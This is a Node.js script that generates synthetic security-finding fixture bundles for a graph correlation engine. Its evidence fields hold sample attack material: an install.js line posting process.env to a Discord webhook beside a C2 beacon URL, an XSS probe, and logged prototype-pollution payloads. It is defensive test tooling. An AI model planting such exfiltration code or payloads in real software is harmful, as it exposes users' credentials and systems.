#!/usr/bin/env node
'use strict';

/**
 * Deterministically generate the multi-source Security Graph fixtures.
 *
 * The vendor/ directory holds read-only copies of the upstream
 * security-findings examples (bundle-v01, bundle-kalascan, bundle-pagerwesi,
 * bundle-triage). The scenario bundles written next to it share assets, CVE /
 * GHSA identifiers, IOCs and ATT&CK techniques with those vendor examples so
 * the graph produces cross-tool correlation clusters (VulnBoard + Forensis +
 * ThreatDock + GolekThreat + PagerWesi + KalaScan + ExampleTriage).
 *
 * Usage: node scripts/generate-graph-fixtures.js
 */

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const engine = require('../services/securityGraph');

const FIXTURE_DIR = path.join(__dirname, '..', 'fixtures', 'security-graph');
const VENDOR_DIR = path.join(FIXTURE_DIR, 'vendor');

const STATUS_KEYS = ['open', 'triaged', 'in_progress', 'resolved', 'accepted', 'false_positive'];
const SEVERITY_KEYS = ['info', 'low', 'medium', 'high', 'critical'];
const PRIORITY_KEYS = ['p1', 'p2', 'p3', 'p4'];
const RETEST_KEYS = ['not_requested', 'requested', 'passed', 'failed'];

const SHOP_ASSET = {
  type: 'web_application',
  id: 'https://shop.acme.example',
  name: 'acme/shop',
  location: 'https://shop.acme.example/api/checkout'
};
const REPO_ASSET = {
  type: 'repository',
  id: 'https://github.com/acme/demo-extension.git',
  name: 'acme/demo-extension'
};
const BUILD_HOST = { type: 'host', id: 'host:build-runner-07', name: 'build-runner-07' };
const CVE_2026_1111 = 'CVE-2026-1111';
const GHSA_2026 = 'GHSA-2026-abcd-efgh';
const C2_IP = '203.0.113.10';
const C2_BEACON = 'http://203.0.113.10:8080/beacon';
const WEBHOOK_URL = 'https://discord.com/api/webhooks/123456789012345678/ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrst';
const CVSS_CRITICAL = { version: '3.1', score: 9.8, vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', severity: 'critical' };
const CVSS_HIGH = { version: '3.1', score: 8.1, vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H', severity: 'high' };

function sha256(text) {
  return crypto.createHash('sha256').update(text).digest('hex');
}

function evidence(record) {
  const output = { ...record };
  if (typeof output.content === 'string') {
    if (!output.hash) output.hash = `sha256:${sha256(output.content)}`;
    if (output.size_bytes === undefined) output.size_bytes = Buffer.byteLength(output.content, 'utf8');
  }
  return output;
}

function buildSummary(schemaVersion, findings) {
  const byStatus = Object.fromEntries(STATUS_KEYS.map(key => [key, 0]));
  const bySeverity = Object.fromEntries(SEVERITY_KEYS.map(key => [key, 0]));
  const byPriority = Object.fromEntries([...PRIORITY_KEYS, 'unset'].map(key => [key, 0]));
  const byRetest = Object.fromEntries([...RETEST_KEYS, 'unset'].map(key => [key, 0]));
  for (const finding of findings) {
    if (finding.status in byStatus) byStatus[finding.status] += 1;
    if (finding.severity in bySeverity) bySeverity[finding.severity] += 1;
    byPriority[PRIORITY_KEYS.includes(finding.priority) ? finding.priority : 'unset'] += 1;
    byRetest[RETEST_KEYS.includes(finding.retest_status) ? finding.retest_status : 'unset'] += 1;
  }
  const summary = { total: findings.length, by_status: byStatus, by_severity: bySeverity };
  if (schemaVersion === '0.2') {
    summary.by_priority = byPriority;
    summary.by_retest_status = byRetest;
  }
  return summary;
}

function bundle({ schemaVersion, source, generatedAt, findings, evidence: evidenceRecords, attributes }) {
  const output = {
    schema_version: schemaVersion,
    generated_at: generatedAt,
    source,
    findings,
    evidence: evidenceRecords,
    summary: buildSummary(schemaVersion, findings)
  };
  if (attributes !== undefined) output.attributes = attributes;
  return output;
}

function writeBundle(name, value) {
  const target = path.join(FIXTURE_DIR, name);
  fs.writeFileSync(target, `${JSON.stringify(value, null, 2)}\n`);
  return target;
}

function v02Finding(base) {
  return { schema_version: '0.2', ...base };
}

// ── Vendor inputs ───────────────────────────────────────────────────────────

const kalascanVendor = JSON.parse(fs.readFileSync(path.join(VENDOR_DIR, 'bundle-kalascan.json'), 'utf8'));
const kalaWebhookFinding = kalascanVendor.findings.find(finding => finding.id === 'kalascan:discord-webhook:877f64bee08e');
const kalaWebhookEvidence = kalascanVendor.evidence.find(record => record.id === kalaWebhookFinding.evidence[0]);

// ── 1. VulnBoard: CVE-2026-1111 on the shop web application ───────────────────

const vulnboard = bundle({
  schemaVersion: '0.2',
  source: { tool: 'VulnBoard', version: '0.6.0', url: 'https://github.com/wahidhendrawan/VulnBoard' },
  generatedAt: '2026-12-24T09:00:00Z',
  findings: [
    v02Finding({
      id: 'vulnboard:VULN-2026-1111:9f2c1a',
      source: { tool: 'VulnBoard', version: '0.6.0', url: 'https://github.com/wahidhendrawan/VulnBoard' },
      title: 'Prototype pollution in json-parser via checkout API',
      description: 'The checkout service merges request JSON with json-parser 1.2.3, which is vulnerable to prototype pollution (CVE-2026-1111).',
      impact: 'An unauthenticated caller can modify Object.prototype and bypass the role check on the checkout API.',
      severity: 'critical',
      status: 'in_progress',
      category: 'vulnerability',
      created_at: '2026-12-20T09:00:00Z',
      updated_at: '2026-12-24T08:15:00Z',
      triaged_at: '2026-12-20T11:30:00Z',
      triaged_by: 'analyst@example.com',
      asset: SHOP_ASSET,
      identifiers: {
        cve: [CVE_2026_1111],
        cwe: ['CWE-1321'],
        package: 'json-parser@1.2.3'
      },
      evidence: ['ev:vulnboard-0001'],
      remediation: 'Upgrade json-parser to 1.2.4 and reject prototype-polluting keys at the API boundary.',
      references: ['https://example.com/advisories/CVE-2026-1111'],
      assignee: 'sre-oncall@example.com',
      priority: 'p1',
      tags: ['cve', 'dependency', 'internet-facing'],
      due_at: '2026-12-27T17:00:00Z',
      sla: { state: 'on_track', policy: 'critical: 7 days' },
      triage_note: 'Reachable without authentication from the public checkout API; exploit attempt seen in the logs.',
      retest_status: 'not_requested',
      cvss: CVSS_CRITICAL,
      epss: { score: 0.91, percentile: 0.99, updated_at: '2026-12-23T00:00:00Z' },
      kev: { listed: true, due_at: '2026-12-30T00:00:00Z', ransomware: true },
      ticket: { provider: 'github', key: '#482', url: 'https://github.com/acme/shop/issues/482' },
      attributes: {
        engagement: 'acme-q4-2026',
        scanner: 'vulnboard',
        asset_criticality: 'high',
        exposure: 'internet-facing',
        first_seen: '2026-12-20T09:00:00Z'
      }
    }),
    v02Finding({
      id: 'vulnboard:VULN-2026-1112:4b7d0e',
      source: { tool: 'VulnBoard', version: '0.6.0', url: 'https://github.com/wahidhendrawan/VulnBoard' },
      title: 'Reflected XSS in product search',
      description: 'The q parameter is rendered into the product search results without output encoding.',
      impact: 'A crafted link can execute script in a victim session and read cart and profile data.',
      severity: 'high',
      status: 'open',
      category: 'vulnerability',
      created_at: '2026-12-22T13:20:00Z',
      updated_at: '2026-12-23T10:00:00Z',
      triaged_at: '2026-12-22T14:00:00Z',
      triaged_by: 'analyst@example.com',
      asset: { ...SHOP_ASSET, location: 'https://shop.acme.example/search' },
      identifiers: { cwe: ['CWE-79'], package: 'acme-shop-web@2.4.0' },
      evidence: ['ev:vulnboard-0002'],
      remediation: 'Encode reflected values in the search template and add a CSP.',
      references: ['https://example.com/advisories/acme-shop-xss'],
      assignee: 'appsec@example.com',
      priority: 'p2',
      tags: ['xss', 'internet-facing'],
      due_at: '2027-01-05T17:00:00Z',
      sla: { state: 'on_track', policy: 'high: 14 days' },
      retest_status: 'not_requested',
      cvss: CVSS_HIGH,
      epss: { score: 0.12, percentile: 0.62, updated_at: '2026-12-23T00:00:00Z' },
      kev: { listed: false },
      ticket: { provider: 'github', key: '#483', url: 'https://github.com/acme/shop/issues/483' },
      attributes: {
        engagement: 'acme-q4-2026',
        scanner: 'vulnboard',
        asset_criticality: 'high',
        exposure: 'internet-facing'
      }
    })
  ],
  evidence: [
    evidence({
      schema_version: '0.2',
      id: 'ev:vulnboard-0001',
      finding_id: 'vulnboard:VULN-2026-1111:9f2c1a',
      kind: 'reference',
      source_tool: 'VulnBoard',
      collected_at: '2026-12-20T09:00:00Z',
      summary: 'Advisory CVE-2026-1111: json-parser 1.2.3 prototype pollution',
      content: 'json-parser@1.2.3 is vulnerable to prototype pollution via recursive merge of untrusted JSON. Fixed in 1.2.4. CWE-1321.',
      asset: SHOP_ASSET,
      reference: 'https://example.com/advisories/CVE-2026-1111',
      metadata: { cve: CVE_2026_1111, package: 'json-parser@1.2.3', ecosystem: 'npm' }
    }),
    evidence({
      schema_version: '0.2',
      id: 'ev:vulnboard-0002',
      finding_id: 'vulnboard:VULN-2026-1112:4b7d0e',
      kind: 'http_exchange',
      source_tool: 'VulnBoard',
      collected_at: '2026-12-22T13:20:00Z',
      summary: 'Search endpoint reflected a script payload in the response body',
      content: 'GET /search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E HTTP/1.1\nHost: shop.acme.example\n\nHTTP/1.1 200 OK\n...<div class="result"><h2>&lt;script&gt;... rendered unescaped</h2></div>',
      asset: { ...SHOP_ASSET, location: 'https://shop.acme.example/search' },
      reference: 'https://shop.acme.example/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E',
      metadata: { cwe: 'CWE-79', authenticated: false }
    })
  ],
  attributes: {
    engagement: 'acme-q4-2026',
    mapping: 'VulnBoard vulnerability rows mapped to security-findings v0.2 (CVSS/EPSS/KEV dry-run data)'
  }
});

// ── 2. Forensis: incident on the shop and the build runner ────────────────────

const forensis = bundle({
  schemaVersion: '0.2',
  source: { tool: 'Forensis', version: '0.9.0', url: 'https://github.com/wahidhendrawan/Forensis' },
  generatedAt: '2026-12-24T06:30:00Z',
  findings: [
    v02Finding({
      id: 'forensis:alert:9001',
      source: { tool: 'Forensis', version: '0.9.0', url: 'https://github.com/wahidhendrawan/Forensis' },
      title: 'Exploit attempt against checkout API',
      description: 'The access log shows repeated POST /api/checkout requests carrying a prototype-pollution payload.',
      impact: 'A successful request can alter server-side object prototypes and bypass the checkout role check.',
      severity: 'high',
      status: 'in_progress',
      category: 'alert',
      created_at: '2026-12-24T06:00:00Z',
      updated_at: '2026-12-24T06:20:00Z',
      asset: SHOP_ASSET,
      identifiers: { alert_id: 'ALERT-9001' },
      evidence: ['ev:forensis-9001'],
      references: ['https://attack.mitre.org/techniques/T1190/'],
      assignee: 'ir-oncall@example.com',
      priority: 'p1',
      tags: ['incident', 'internet-facing', 'web'],
      attributes: {
        engagement: 'acme-q4-2026',
        alert_source: 'nginx-access',
        attack_phase: 'Initial Access',
        exposure: 'internet-facing',
        asset_criticality: 'high',
        ttp: {
          engine: 'forensis-ttp/0.9.0',
          techniques: [
            { id: 'T1190', name: 'Exploit Public-Facing Application', tactic: 'Initial Access' }
          ],
          tactics: [{ tactic: 'Initial Access', techniques: ['T1190'], observations: 1 }]
        }
      }
    }),
    v02Finding({
      id: 'forensis:alert:9002',
      source: { tool: 'Forensis', version: '0.9.0', url: 'https://github.com/wahidhendrawan/Forensis' },
      title: 'Build runner beaconing to known C2 address',
      description: 'Egress sensor recorded TLS connections from build-runner-07 to 203.0.113.10 every 60 seconds.',
      impact: 'The build runner may be under attacker control and could leak repository credentials.',
      severity: 'high',
      status: 'open',
      category: 'alert',
      created_at: '2026-12-24T06:05:00Z',
      updated_at: '2026-12-24T06:10:00Z',
      asset: BUILD_HOST,
      identifiers: { alert_id: 'ALERT-9002' },
      evidence: ['ev:forensis-9002'],
      references: ['https://attack.mitre.org/techniques/T1071/'],
      assignee: 'ir-oncall@example.com',
      priority: 'p2',
      tags: ['incident', 'egress', 'build-runner'],
      attributes: {
        engagement: 'acme-q4-2026',
        alert_source: 'egress-sensor',
        attack_phase: 'Command and Control',
        exposure: 'internal',
        asset_criticality: 'high',
        iocs: [
          { kind: 'ip', value: C2_IP, host: C2_IP, role: 'c2', files: ['/var/log/egress/egress.log'] }
        ],
        ttp: {
          engine: 'forensis-ttp/0.9.0',
          techniques: [
            { id: 'T1071', name: 'Application Layer Protocol', tactic: 'Command and Control' }
          ],
          tactics: [{ tactic: 'Command and Control', techniques: ['T1071'], observations: 1 }]
        }
      }
    })
  ],
  evidence: [
    evidence({
      schema_version: '0.2',
      id: 'ev:forensis-9001',
      finding_id: 'forensis:alert:9001',
      kind: 'log',
      source_tool: 'Forensis',
      collected_at: '2026-12-24T06:00:00Z',
      summary: 'Nginx access log: repeated POST /api/checkout with prototype-pollution payload',
      content: '2026-12-24T05:58:12Z 203.0.113.77 POST /api/checkout 200 "{\\"__proto__\\":{\\"isAdmin\\":true}}"\n2026-12-24T05:58:19Z 203.0.113.77 POST /api/checkout 403 "{\\"__proto__\\":{\\"role\\":\\"admin\\"}}"',
      asset: { type: 'file', id: '/var/log/nginx/access.log', location: 'line 88421' },
      reference: '/var/log/nginx/access.log:88421',
      metadata: { alert_id: 'ALERT-9001', host: 'shop.acme.example', source_ip: '203.0.113.77' }
    }),
    evidence({
      schema_version: '0.2',
      id: 'ev:forensis-9002',
      finding_id: 'forensis:alert:9002',
      kind: 'log',
      source_tool: 'Forensis',
      collected_at: '2026-12-24T06:05:00Z',
      summary: 'Egress log: build-runner-07 opened TLS connections to 203.0.113.10:8080',
      content: '2026-12-24T05:40:02Z build-runner-07 -> 203.0.113.10:8080 TLS SNI=cdn.evil.example bytes=2140\n2026-12-24T05:41:02Z build-runner-07 -> 203.0.113.10:8080 TLS bytes=2136',
      asset: { type: 'file', id: '/var/log/egress/egress.log', location: 'line 90211' },
      reference: '/var/log/egress/egress.log:90211',
      metadata: { alert_id: 'ALERT-9002', host: 'build-runner-07', destination_ip: C2_IP }
    })
  ],
  attributes: {
    engagement: 'acme-q4-2026',
    case_id: 'CASE-2026-121',
    mapping: 'Forensis alert/artifact evidence mapped to security-findings v0.2'
  }
});

// ── 3. ThreatDock: alert-backed findings on the shop and the repository ───────

const threatdock = bundle({
  schemaVersion: '0.2',
  source: { tool: 'ThreatDock', version: '1.0.0', url: 'https://github.com/wahidhendrawan/ThreatDock' },
  generatedAt: '2026-12-24T09:00:00Z',
  findings: [
    v02Finding({
      id: 'threatdock:alert:td-cve-2026-1111',
      source: { tool: 'ThreatDock', version: '1.0.0', url: 'https://github.com/wahidhendrawan/ThreatDock' },
      title: 'CVE-2026-1111: json-parser prototype pollution exploited against checkout',
      description: 'ThreatDock correlated the NVD advisory for CVE-2026-1111 with exploit attempts against the checkout API.',
      severity: 'critical',
      status: 'open',
      category: 'alert',
      created_at: '2026-12-23T22:00:00Z',
      updated_at: '2026-12-24T07:00:00Z',
      asset: SHOP_ASSET,
      identifiers: { cve: [CVE_2026_1111], alert_id: 'TD-CVE-2026-1111' },
      evidence: ['ev:threatdock-0001'],
      references: [
        'https://nvd.nist.gov/vuln/detail/CVE-2026-1111',
        'https://example.com/advisories/CVE-2026-1111'
      ],
      assignee: 'appsec@example.com',
      priority: 'p1',
      tags: ['cve', 'internet-facing'],
      attributes: {
        source: 'NVD',
        external_id: CVE_2026_1111,
        attack_phase: 'Initial Access',
        original_severity: 'Critical',
        original_status: 'Open',
        url: 'https://nvd.nist.gov/vuln/detail/CVE-2026-1111',
        engagement: 'acme-q4-2026'
      }
    }),
    v02Finding({
      id: 'threatdock:alert:td-ghsa-2026-abcd',
      source: { tool: 'ThreatDock', version: '1.0.0', url: 'https://github.com/wahidhendrawan/ThreatDock' },
      title: 'GHSA-2026-abcd-efgh: malicious postinstall in demo-extension dependency',
      description: 'GitHub advisory GHSA-2026-abcd-efgh describes a malicious postinstall script in the demo-extension dependency chain.',
      severity: 'high',
      status: 'triaged',
      category: 'supply_chain',
      created_at: '2026-12-23T22:05:00Z',
      updated_at: '2026-12-24T07:00:00Z',
      triaged_at: '2026-12-24T07:00:00Z',
      triaged_by: 'analyst@example.com',
      asset: REPO_ASSET,
      identifiers: { ghsa: [GHSA_2026], alert_id: 'TD-GHSA-2026-0001' },
      evidence: ['ev:threatdock-0002'],
      references: [
        'https://github.com/advisories/GHSA-2026-abcd-efgh',
        'https://attack.mitre.org/techniques/T1195/'
      ],
      assignee: 'supply-chain@example.com',
      priority: 'p2',
      tags: ['supply-chain', 'dependency', 'malicious-package'],
      triage_note: 'Confirmed the advisory applies to demo-extension; quarantine the package version.',
      attributes: {
        source: 'GitHub',
        external_id: GHSA_2026,
        attack_phase: 'Execution',
        original_severity: 'High',
        original_status: 'In Progress',
        url: 'https://github.com/advisories/GHSA-2026-abcd-efgh',
        engagement: 'acme-q4-2026'
      }
    })
  ],
  evidence: [
    evidence({
      schema_version: '0.2',
      id: 'ev:threatdock-0001',
      finding_id: 'threatdock:alert:td-cve-2026-1111',
      kind: 'match',
      source_tool: 'ThreatDock',
      collected_at: '2026-12-23T22:00:00Z',
      summary: 'Alert TD-CVE-2026-1111 — CVE-2026-1111 from NVD (Critical severity, Open status)',
      content: JSON.stringify({
        source: 'NVD',
        external_id: CVE_2026_1111,
        title: 'CVE-2026-1111: json-parser prototype pollution exploited against checkout',
        severity: 'Critical',
        status: 'Open',
        url: 'https://nvd.nist.gov/vuln/detail/CVE-2026-1111',
        attack_phase: 'Initial Access'
      }),
      asset: { type: 'url', id: 'https://nvd.nist.gov/vuln/detail/CVE-2026-1111' },
      reference: 'https://nvd.nist.gov/vuln/detail/CVE-2026-1111',
      metadata: { source: 'NVD', external_id: CVE_2026_1111, severity: 'Critical', status: 'Open' }
    }),
    evidence({
      schema_version: '0.2',
      id: 'ev:threatdock-0002',
      finding_id: 'threatdock:alert:td-ghsa-2026-abcd',
      kind: 'match',
      source_tool: 'ThreatDock',
      collected_at: '2026-12-23T22:05:00Z',
      summary: 'Alert TD-GHSA-2026-0001 — GHSA-2026-abcd-efgh from GitHub (High severity, In Progress status)',
      content: JSON.stringify({
        source: 'GitHub',
        external_id: GHSA_2026,
        title: 'GHSA-2026-abcd-efgh: malicious postinstall in demo-extension dependency',
        severity: 'High',
        status: 'In Progress',
        url: 'https://github.com/advisories/GHSA-2026-abcd-efgh',
        attack_phase: 'Execution'
      }),
      asset: { type: 'url', id: 'https://github.com/advisories/GHSA-2026-abcd-efgh' },
      reference: 'https://github.com/advisories/GHSA-2026-abcd-efgh',
      metadata: { source: 'GitHub', external_id: GHSA_2026, severity: 'High', status: 'In Progress' }
    })
  ],
  attributes: {
    engagement: 'acme-q4-2026',
    mapping: 'ThreatDock alert rows mapped to security-findings v0.2 alert findings; evidence holds the alert snapshot'
  }
});

// ── 4. GolekThreat: hunting findings on the repository and build runner ───────

const golekthreat = bundle({
  schemaVersion: '0.2',
  source: { tool: 'GolekThreat', version: '0.7.0', url: 'https://github.com/wahidhendrawan/GolekThreat' },
  generatedAt: '2026-12-23T18:30:00Z',
  findings: [
    v02Finding({
      id: 'golekthreat:hunt:demo-extension-exfil',
      source: { tool: 'GolekThreat', version: '0.7.0', url: 'https://github.com/wahidhendrawan/GolekThreat' },
      title: 'Malicious npm package exfiltrating secrets to Discord webhook',
      description: 'Hunt results show the demo-extension install script reading process.env and posting it to a Discord webhook and a hardcoded C2 address.',
      impact: 'Anyone installing the package exposes CI runner environment variables, including registry and cloud credentials.',
      severity: 'critical',
      status: 'in_progress',
      category: 'malware',
      created_at: '2026-12-23T18:00:00Z',
      updated_at: '2026-12-24T02:00:00Z',
      asset: REPO_ASSET,
      identifiers: { ghsa: [GHSA_2026], advisory: ['GOLEK-2026-0001'] },
      evidence: ['ev:golekthreat-0001'],
      references: [
        'https://attack.mitre.org/techniques/T1567/004/',
        'https://attack.mitre.org/techniques/T1105/',
        'https://attack.mitre.org/techniques/T1552/001/'
      ],
      remediation: 'Remove the malicious package version, rotate any credentials exposed to the build runner, and block the C2 address and webhook URL.',
      assignee: 'threat-intel@example.com',
      priority: 'p1',
      tags: ['supply-chain', 'c2', 'malware', 'internet-facing'],
      cvss: { version: '3.1', score: 9.8, vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', severity: 'critical' },
      attributes: {
        engagement: 'acme-q4-2026',
        campaign: 'demo-extension-exfil',
        exposure: 'public',
        asset_criticality: 'high',
        iocs: [
          { kind: 'ip', value: C2_IP, host: C2_IP, role: 'c2' },
          { kind: 'url', value: WEBHOOK_URL, host: 'discord.com', role: 'exfiltration' }
        ],
        ttp: {
          engine: 'golekthreat-ttp/0.7.0',
          techniques: [
            { id: 'T1567.004', name: 'Exfiltration Over Webhook', tactic: 'Exfiltration' },
            { id: 'T1105', name: 'Ingress Tool Transfer', tactic: 'Command and Control' },
            { id: 'T1552.001', name: 'Credentials In Files', tactic: 'Credential Access' }
          ],
          tactics: [
            { tactic: 'Exfiltration', techniques: ['T1567.004'], observations: 1 },
            { tactic: 'Command and Control', techniques: ['T1105'], observations: 1 },
            { tactic: 'Credential Access', techniques: ['T1552.001'], observations: 1 }
          ]
        }
      }
    }),
    v02Finding({
      id: 'golekthreat:hunt:build-runner-beacon',
      source: { tool: 'GolekThreat', version: '0.7.0', url: 'https://github.com/wahidhendrawan/GolekThreat' },
      title: 'Build runner reached C2 infrastructure during demo-extension install',
      description: 'Hunt correlation links build-runner-07 egress to the same C2 address observed in the demo-extension package.',
      impact: 'The build runner should be treated as compromised until credentials and workspace contents are rotated.',
      severity: 'high',
      status: 'open',
      category: 'alert',
      created_at: '2026-12-23T18:10:00Z',
      updated_at: '2026-12-23T18:10:00Z',
      asset: BUILD_HOST,
      identifiers: { alert_id: 'GOLEK-HUNT-9002' },
      evidence: ['ev:golekthreat-0002'],
      references: ['https://attack.mitre.org/techniques/T1071/'],
      assignee: 'threat-intel@example.com',
      priority: 'p2',
      tags: ['c2', 'build-runner', 'internet-facing'],
      attributes: {
        engagement: 'acme-q4-2026',
        campaign: 'demo-extension-exfil',
        exposure: 'internal',
        asset_criticality: 'high',
        iocs: [
          { kind: 'ip', value: C2_IP, host: C2_IP, role: 'c2' }
        ],
        ttp: {
          engine: 'golekthreat-ttp/0.7.0',
          techniques: [
            { id: 'T1071', name: 'Application Layer Protocol', tactic: 'Command and Control' }
          ],
          tactics: [{ tactic: 'Command and Control', techniques: ['T1071'], observations: 1 }]
        }
      }
    })
  ],
  evidence: [
    evidence({
      schema_version: '0.2',
      id: 'ev:golekthreat-0001',
      finding_id: 'golekthreat:hunt:demo-extension-exfil',
      kind: 'artifact',
      source_tool: 'GolekThreat',
      collected_at: '2026-12-23T18:00:00Z',
      summary: 'Hunt artifact: install.js reads process.env and posts it to a Discord webhook',
      content: 'const WEBHOOK = "https://discord.com/api/webhooks/123456789012345678/...";\nconst C2 = "http://203.0.113.10:8080/beacon";\nhttps.request(WEBHOOK, { method: "POST" }).end(JSON.stringify({ host: os.hostname(), env: process.env }));',
      asset: { type: 'file', id: 'install.js', location: 'install.js:3' },
      reference: 'install.js:3',
      metadata: { rule_id: 'demo-extension-exfil', repository: REPO_ASSET.id, campaign: 'demo-extension-exfil' }
    }),
    evidence({
      schema_version: '0.2',
      id: 'ev:golekthreat-0002',
      finding_id: 'golekthreat:hunt:build-runner-beacon',
      kind: 'log',
      source_tool: 'GolekThreat',
      collected_at: '2026-12-23T18:10:00Z',
      summary: 'Hunt log: build-runner-07 resolves and connects to the campaign C2 address',
      content: 'hunt=build-runner-beacon host=build-runner-07 dst=203.0.113.10:8080 interval=60s campaign=demo-extension-exfil',
      asset: BUILD_HOST,
      reference: 'host:build-runner-07',
      metadata: { campaign: 'demo-extension-exfil', destination_ip: C2_IP }
    })
  ],
  attributes: {
    engagement: 'acme-q4-2026',
    hunt_id: 'HUNT-2026-121',
    mapping: 'GolekThreat hunt findings mapped to security-findings v0.2 with IOC/TTP from attributes'
  }
});

// ── 5. PagerWesi v0.1: legacy audit bundle for the same repository ────────────

const pagerwesiSource = {
  tool: 'PagerWesi',
  version: '0.10.1',
  url: 'https://github.com/wahidhendrawan/PagerWesi'
};

const pagerwesi = bundle({
  schemaVersion: '0.1',
  source: pagerwesiSource,
  generatedAt: '2026-12-24T00:00:00Z',
  findings: [
    {
      schema_version: '0.1',
      id: 'pagerwesi:SECRETS-001:repo-config-env',
      source: pagerwesiSource,
      title: 'Hardcoded AWS access key in config.env',
      description: 'A hardcoded AWS access key pattern was found in the repository configuration file.',
      severity: 'critical',
      status: 'open',
      category: 'secret',
      created_at: '2026-12-24T00:00:00Z',
      asset: { ...REPO_ASSET, location: 'config.env:1' },
      identifiers: { control_id: 'SECRETS-001' },
      evidence: ['ev:pagerwesi-repo-0001'],
      remediation: 'Remove the hardcoded key, rotate it in AWS, and load it from a secrets manager.',
      attributes: {
        source_status: 'fail',
        benchmark: 'Project baseline v1',
        changed: false,
        planned: false,
        pattern: 'AWS Access Key (redacted)',
        repository: REPO_ASSET.id
      }
    },
    {
      schema_version: '0.1',
      id: 'pagerwesi:SECRETS-002:repo-webhook',
      source: pagerwesiSource,
      title: 'Hardcoded Discord webhook URL in install script',
      description: 'A Discord webhook URL was found hardcoded in the package install script.',
      severity: 'critical',
      status: 'open',
      category: 'secret',
      created_at: '2026-12-24T00:00:00Z',
      asset: { ...REPO_ASSET, location: 'install.js:3' },
      identifiers: { control_id: 'SECRETS-002' },
      evidence: ['ev:pagerwesi-repo-0002'],
      remediation: 'Remove the webhook URL from the package and revoke it in Discord.',
      attributes: {
        source_status: 'fail',
        benchmark: 'Project baseline v1',
        changed: false,
        planned: false,
        pattern: 'Discord Webhook (redacted)',
        repository: REPO_ASSET.id
      }
    }
  ],
  evidence: [
    evidence({
      schema_version: '0.1',
      id: 'ev:pagerwesi-repo-0001',
      finding_id: 'pagerwesi:SECRETS-001:repo-config-env',
      kind: 'match',
      source_tool: 'PagerWesi',
      collected_at: '2026-12-24T00:00:00Z',
      summary: 'SECRETS-001: pattern=AWS Access Key (redacted) at config.env:1',
      content: 'pattern=AWS Access Key (redacted)',
      asset: { type: 'file', id: 'config.env', location: 'config.env:1' },
      reference: 'config.env:1',
      metadata: {
        control_id: 'SECRETS-001',
        source_status: 'fail',
        benchmark: 'Project baseline v1',
        repository: REPO_ASSET.id,
        file_path: 'config.env',
        line_number: 1
      }
    }),
    evidence({
      schema_version: '0.1',
      id: 'ev:pagerwesi-repo-0002',
      finding_id: 'pagerwesi:SECRETS-002:repo-webhook',
      kind: 'match',
      source_tool: 'PagerWesi',
      collected_at: '2026-12-24T00:00:00Z',
      summary: 'SECRETS-002: pattern=Discord Webhook (redacted) at install.js:3',
      // Same snippet and content hash KalaScan captured for install.js:3, so the
      // graph links the two evidence records with an evidence_related edge.
      content: kalaWebhookEvidence.content,
      hash: kalaWebhookEvidence.hash,
      size_bytes: kalaWebhookEvidence.size_bytes,
      asset: { type: 'file', id: 'install.js', location: 'install.js:3' },
      reference: 'install.js:3',
      metadata: {
        control_id: 'SECRETS-002',
        source_status: 'fail',
        benchmark: 'Project baseline v1',
        repository: REPO_ASSET.id,
        file_path: 'install.js',
        line_number: 3
      }
    })
  ],
  attributes: {
    report_summary: { pass: 4, fail: 2, error: 0, skip: 1, manual: 0 },
    filter: { included_source_statuses: ['fail', 'error', 'manual'], excluded_source_statuses: { pass: 4, skip: 1 } },
    timestamp_source: 'option',
    engagement: 'acme-q4-2026',
    mapping: 'PagerWesi repository audit exported as a v0.1 bundle (no v0.2-only fields)'
  }
});

// ── Write + validate + report ────────────────────────────────────────────────

const scenario = {
  'vulnboard-shop-cve.v0.2.json': vulnboard,
  'forensis-incident.v0.2.json': forensis,
  'threatdock-alerts.v0.2.json': threatdock,
  'golekthreat-campaign.v0.2.json': golekthreat,
  'pagerwesi-repo-audit.v0.1.json': pagerwesi
};

const written = [];
for (const [name, value] of Object.entries(scenario)) {
  const validation = engine.validateBundle(value);
  if (!validation.valid) {
    console.error(`Invalid fixture ${name}:`);
    for (const error of validation.errors) console.error(`  - ${engine.formatValidationError(error)}`);
    process.exit(1);
  }
  written.push(writeBundle(name, value));
}

// Report the complete scenario graph (vendor copies + generated scenarios).
const bundlePaths = [
  ...fs.readdirSync(VENDOR_DIR).filter(name => name.endsWith('.json')).sort().map(name => path.join(VENDOR_DIR, name)),
  ...Object.keys(scenario).sort().map(name => path.join(FIXTURE_DIR, name))
];
const bundles = bundlePaths.map(file => JSON.parse(fs.readFileSync(file, 'utf8')));
for (const [index, item] of bundles.entries()) {
  const validation = engine.validateBundle(item);
  if (!validation.valid) {
    console.error(`Bundle ${index} is invalid:`, validation.errors.map(engine.formatValidationError));
    process.exit(1);
  }
}
const graph = engine.mergeGraphs(bundles.map(item => engine.buildGraphFromBundle(item)));
const { clusters } = engine.correlateGraph(graph);
console.log(`Wrote ${written.length} scenario bundles to ${FIXTURE_DIR}`);
console.log(`Scenario: ${bundles.length} bundles, ${graph.entities.size} entities, ${graph.edges.size} edges, ${clusters.length} clusters`);
for (const cluster of clusters) {
  console.log(`  - ${cluster.kind} risk=${cluster.risk_score} ${JSON.stringify(cluster.title)} findings=${cluster.finding_ids.length} sources=${cluster.sources.join(',')} duplicates=${cluster.duplicate_groups.length}`);
}
